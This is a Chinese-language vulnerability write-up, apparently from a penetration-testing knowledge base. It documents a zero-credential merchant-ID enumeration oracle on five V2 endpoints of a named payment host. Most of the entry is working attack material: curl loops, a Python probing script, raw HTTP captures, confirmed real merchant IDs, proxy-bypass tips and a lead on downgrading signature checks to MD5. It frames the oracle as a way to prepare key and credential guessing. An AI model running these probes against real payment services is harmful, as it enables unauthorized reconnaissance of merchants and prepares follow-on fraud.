# pay.bei-bei.shop V2 五资金端点：商户号存在性判断先于验签（零凭据枚举真实 pid）

## 一句话结论
对 V2 的五个资金端点 POST 一份**永远不可能通过验签**的 form body（`sign=QUFBQQ==`），服务端会先查 `pid` 是否存在：
- **真实商户** → `HTTP 200 / 59B / {"code":-3,"msg":"签名校验失败，商户公钥错误"}`（已越过存在性判断，进入验签层）
- **不存在** → `HTTP 200 / 38B / {"code":-1,"msg":"商户不存在！"}`（在验签之前就短路返回）

长度 + 文案 + code 三重可分，零 Cookie / 零 Authorization / 零密钥即可逐点标定任意 pid 是否为本平台真实商户。

## 0. 与已有条目的关系（先看，避免重复劳动）
| 已有条目 | 端点族 | 判据 | 关系 |
|---|---|---|---|
| 本条（V2 五资金端点） | `/api/pay/query`、`/api/pay/refund`、`/api/pay/close`、`/api/transfer/query`、`/api/transfer/balance` | 59B「签名校验失败，商户公钥错误」 vs 38B「商户不存在！」 | 新入口族 + 新文案集 |
| `pay-bei-bei-shop-api-json-family-method-check-missing-errorc`（kb#27985） | `/api/pay/create`、`/api/merchant/info`、`/api/merchant/orders`、`/api/transfer/submit`、`/api/pay/notify` | 30B/41B/41B/38B/59B 五级错误码分层（端点存在性） | 同一 `pay.bei-bei.shop` `/api/*` 族、同一「参数校验先于验签」根因；本条补的是**商户号存在性**二值 oracle。注意：kb#27985 里「未泄露任何商户号」的边界在本条被推翻 |
| `pay-bei-bei-shop-api-php-merchant-pid-existence-oracle-befor`（kb#27940） | `/api.php?act=query|order|orders|settle|refund`（V1 表单网关） | 56B「商户密钥错误」 vs 52B「商户ID不存在」 | 同 host 不同入口族、不同文案集、不同 code，**不要混用判据** |
| `pay-ai-airdrop-api-php-merchant-pid-existence-oracle`（kb#27616）、`xarrpay-mapi-php-pid-existence-oracle-before-sign`（kb#27815） | 其他目标的易支付系 `/api.php`、`/mapi.php` | 另一套体积/文案 | 同弱点族（先查商户后验签），可作横向比对的模板 |

> 报告口径：可按「端点族」分列（推荐，因为错误码/体积/文案完全不同），也可与 kb#27940 按同一根因合并为「易支付系商户号零凭据可枚举」。

## 1. 前置条件
- 目标 443 可达（本实例 Cloudflare 前置，`server: cloudflare`，`cf-ray: ...-FRA`）。
- 零账号、零 Cookie、零 Authorization、零 CSRF、零 Referer。
- `sign_type=RSA` 且 `sign` 用任意非法常量即可（本次恒用 `QUFBQQ==`，即 base64 "AAAA"）；**无需持有任何有效签名或商户密钥**。
- 必须 `curl -sk --noproxy '*'` 直连（python 用 `trust_env=False` / `ProxyHandler({})`）；串行间隔 **≥2s**；预算 ≤50 发/入口、≤5 分钟；只做点值抽样，不做区间扫段、不做字典式凭据强度验证。

## 2. 主判据：两发定生死（只改 pid）
```bash
H='https://<pay-host>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
for pid in 999999 1001; do
  curl -sk --noproxy '*' -A "$UA" -o b.txt \
    -w "pid=$pid http=%{http_code} size=%{size_download}B\n" \
    -X POST "$H/api/transfer/balance" \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data "pid=$pid&timestamp=1794439049&sign_type=RSA&sign=QUFBQQ=="
  cat b.txt; echo; sleep 2
done
```
实测：
```http
POST /api/transfer/balance HTTP/2
Host: <pay-host>
User-Agent: Mozilla/5.0 ... Chrome/130.0.0.0 Safari/537.36
Content-Type: application/x-www-form-urlencoded

pid=999999&timestamp=1794439049&sign_type=RSA&sign=QUFBQQ==

HTTP/2 200
Content-Type: application/json; charset=UTF-8
Content-Length: 38

{"code":-1,"msg":"商户不存在！"}
```
```http
POST /api/transfer/balance HTTP/2
Host: <pay-host>
Content-Type: application/x-www-form-urlencoded

pid=1001&timestamp=1794439049&sign_type=RSA&sign=QUFBQQ==

HTTP/2 200
Content-Type: application/json; charset=UTF-8
Content-Length: 59

{"code":-3,"msg":"签名校验失败，商户公钥错误"}
```
判据：**同 URL、同 body、只改 pid，回包从 38B 切到 59B 且文案/错误码同时切换** → 存在性判断先于验签，且结果二值可分。

## 3. 判据速查表
| 观测（全部 HTTP 200，`application/json; charset=UTF-8`） | 长度 | 含义 |
|---|---|---|
| `{"code":-1,"msg":"商户不存在！"}` | **38B** | pid 不存在，**未进入验签层**（短路返回） |
| `{"code":-3,"msg":"签名校验失败，商户公钥错误"}` | **59B** | pid 存在，已进入 RSA 验签层并被拒 |
| `{"code":-4,"msg":"未传入任何参数"}` | 41B | 空表单 / GET / OPTIONS，落到参数层（无鉴权前置） |
| `{"code":-3,"msg":"<sign_type>签名校验失败"}` | 41B | `sign_type` 未做白名单，被原样拼进文案（见 §7） |

## 4. 五端点同口径（枚举面覆盖多条业务线）
同一份 body（`pid=999999&timestamp=1794439049&sign_type=RSA&sign=QUFBQQ==`）依次打：
```bash
for p in /api/pay/query /api/pay/refund /api/pay/close /api/transfer/query /api/transfer/balance; do
  curl -sk --noproxy '*' -o b.txt -w "%{http_code} %{size_download}B  $p  " \
    -X POST "$H$p" -H 'Content-Type: application/x-www-form-urlencoded' \
    --data 'pid=999999&timestamp=1794439049&sign_type=RSA&sign=QUFBQQ=='
  cat b.txt; echo; sleep 2
done
```
实测（不存在 pid）：
```
/api/pay/query      → 200 | 38B | {"code":-1,"msg":"商户不存在！"}
/api/pay/refund     → 200 | 38B | {"code":-1,"msg":"商户不存在！"}
/api/pay/close      → 200 | 38B | {"code":-1,"msg":"商户不存在！"}
/api/transfer/query → 200 | 38B | {"code":-1,"msg":"商户不存在！"}
/api/transfer/balance → 200 | 38B | {"code":-1,"msg":"商户不存在！"}
```
替换成真实 pid（本实例 1000 / 1001）时五端点均切到 59B 验签失败文案 → oracle 可跨业务线复用。

## 5. 枚举方法与号段特征
本实例实测：
- **真实**：`1000`、`1001`（同号段连续命中）
- **不存在**：`1`、`99999`、`999999`、`1002`、`1003`、`1004`、`1005`

→ 真实商户号**并不密集于 1000 段**，只测 1000/1001 附近会低估暴露面；枚举要覆盖更大号段，但必须遵守预算（≤50 发/入口、≤5 分钟、串行 ≥2s），只做点值抽样或按业务文档/前端泄露的号段定向取值，禁止整段扫。

```python
# 最小可复现枚举骨架（串行 ≥2s，命中即停，遵守预算）
import time, requests
S = requests.Session(); S.trust_env = False          # 必须绕开本机 mitm 代理
H = "https://<pay-host>"; UA = "Mozilla/5.0 ... Chrome/130.0.0.0 Safari/537.36"
def probe(pid):
    r = S.post(f"{H}/api/transfer/balance",
               data={"pid": pid, "timestamp": "1794439049",
                     "sign_type": "RSA", "sign": "QUFBQQ=="},
               headers={"User-Agent": UA,
                        "Content-Type": "application/x-www-form-urlencoded"},
               timeout=15, verify=False)
    b = r.content
    if r.status_code == 200 and len(b) == 59 and b"签名校验失败" in b:
        return True      # 真实商户
    if r.status_code == 200 and len(b) == 38 and b"商户不存在" in b:
        return False     # 不存在
    raise RuntimeError(f"第三种状态，别当结论: {r.status_code} {len(b)}B {b[:80]!r}")
for pid in [1000, 1001, 1002, 1003]:
    print(pid, probe(pid)); time.sleep(2.0)
```

## 6. 阴性对照与抗噪
- **阴性对照**：`pid=1 / 99999 / 999999` 与连续号段 `1002–1005` 全部 38B「商户不存在！」
- **阳性对照**：`pid=1000 / 1001` 全部 59B「签名校验失败，商户公钥错误」
- **可重复性**：同一 pid 反复打，文案与长度恒定；不同 pid 之间才切换 → 排除随机噪声。
- **限流识别**：若出现空 body、CF 挑战页或非 JSON，先降到 ≥2s 重测，**不要把限流/边缘页当成分叉结论**。

## 7. 边界与旁证（勿升级结论）
1. **验签未被突破**：所有请求的 `sign` 恒为非法常量 `QUFBQQ==`，从未持有任何有效签名或商户密钥；`-3` 只证明"进了验签层"，不证明任何业务可达。
2. **`sign_type` 未做白名单**（行为已记录，本次未打通）：`sign_type=MD5` → `HTTP 200 / 41B / {"code":-3,"msg":"MD5签名校验失败"}`；`sign_type=XYZ` → `41B / {"code":-3,"msg":"XYZ签名校验失败"}`——说明 V2 端点保留了 V1 的 MD5 兼容验签分支，**验签强度可能由调用方降级为对称 MD5**。本次未取得任何真实商户 KEY，该分支未打通，仅作后续深挖线索（不要在报告里写成"已绕过"）。
3. **方法检查缺失**：五端点对 `GET` / `OPTIONS` 均不返 405、无 `Allow` 头，空表单一律 `{"code":-4,"msg":"未传入任何参数"}` → 鉴权不前置，但也不泄露数据。
4. **资金侧零动作**：未调用 `/api/transfer/submit`，未填任何收款账户，未触达 `/api/pay/refund`、`/api/pay/close` 的业务路径，44 发全部停留在参数/验签校验层。

## 8. 常见失败原因
1. **走平台 mitm / HTTP 代理**：TLS EOF 或响应体被改写 → 全阴性假结论。必须 `--noproxy '*'` / `trust_env=False`。
2. **请求过密**：触发 CF 频控或空回，38B/59B 都测不出来；先降速到 ≥2s。
3. **只测 `pid=1` 就下"无 oracle"结论**：本实例真实号段是 4 位数（1000/1001），必须先从业务文档、前端示例或相邻系统泄露值取一个正控。
4. **拿 V1 `/api.php` 的 52B/56B 判据套 V2**：两套入口族文案与体积极易混判（见 §0）。
5. **把 59B 当成"接口可用"**：59B 只代表 pid 存在且验签被拒，业务层未执行。
6. **忽略 41B 与 38B 的混淆**：`{"code":-4,"msg":"未传入任何参数"}` 与 `{"code":-3,"msg":"缺少签名参数"}` 都是 38–41B，**必须连 `code` 和 `msg` 一起判，不能只看长度**。

## 9. 原始留档（零 Cookie / 零 Authorization，curl -sk --noproxy '*'，串行 ≥2s）
```http
POST /api/transfer/balance HTTP/2
Host: <pay-host>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36
Content-Type: application/x-www-form-urlencoded

pid=1001&timestamp=1794439049&sign_type=RSA&sign=QUFBQQ==

HTTP/2 200
Content-Type: application/json; charset=UTF-8
Content-Length: 59

{"code":-3,"msg":"签名校验失败，商户公钥错误"}
```
```http
POST /api/transfer/balance HTTP/2
Host: <pay-host>
Content-Type: application/x-www-form-urlencoded

pid=999999&timestamp=1794439049&sign_type=RSA&sign=QUFBQQ==

HTTP/2 200
Content-Type: application/json; charset=UTF-8
Content-Length: 38

{"code":-1,"msg":"商户不存在！"}
```
```text
pid=1000   → 200 | 59B | 签名校验失败，商户公钥错误
pid=1001   → 200 | 59B | 签名校验失败，商户公钥错误
pid=1      → 200 | 38B | 商户不存在！
pid=99999  → 200 | 38B | 商户不存在！
pid=999999 → 200 | 38B | 商户不存在！
pid=1002   → 200 | 38B | 商户不存在！
pid=1003   → 200 | 38B | 商户不存在！
pid=1004   → 200 | 38B | 商户不存在！
pid=1005   → 200 | 38B | 商户不存在！
```

## 10. 影响与边界
- **影响**：零凭据、零密钥即可逐点标定任意 pid 是否为本平台真实商户，为后续授权内的商户端弱凭据验证、商户密钥猜测、对账/结算接口定向测试提供精确打击面；同时暴露服务端"先查商户后验签"的实现缺陷，属于可被自动化利用的信息泄露。
- **未取得**：任何商户密钥、商户余额、结算账户、订单、回调密钥；未发起支付、退款、转账；未扫全站号段。
- 严重度 **medium**。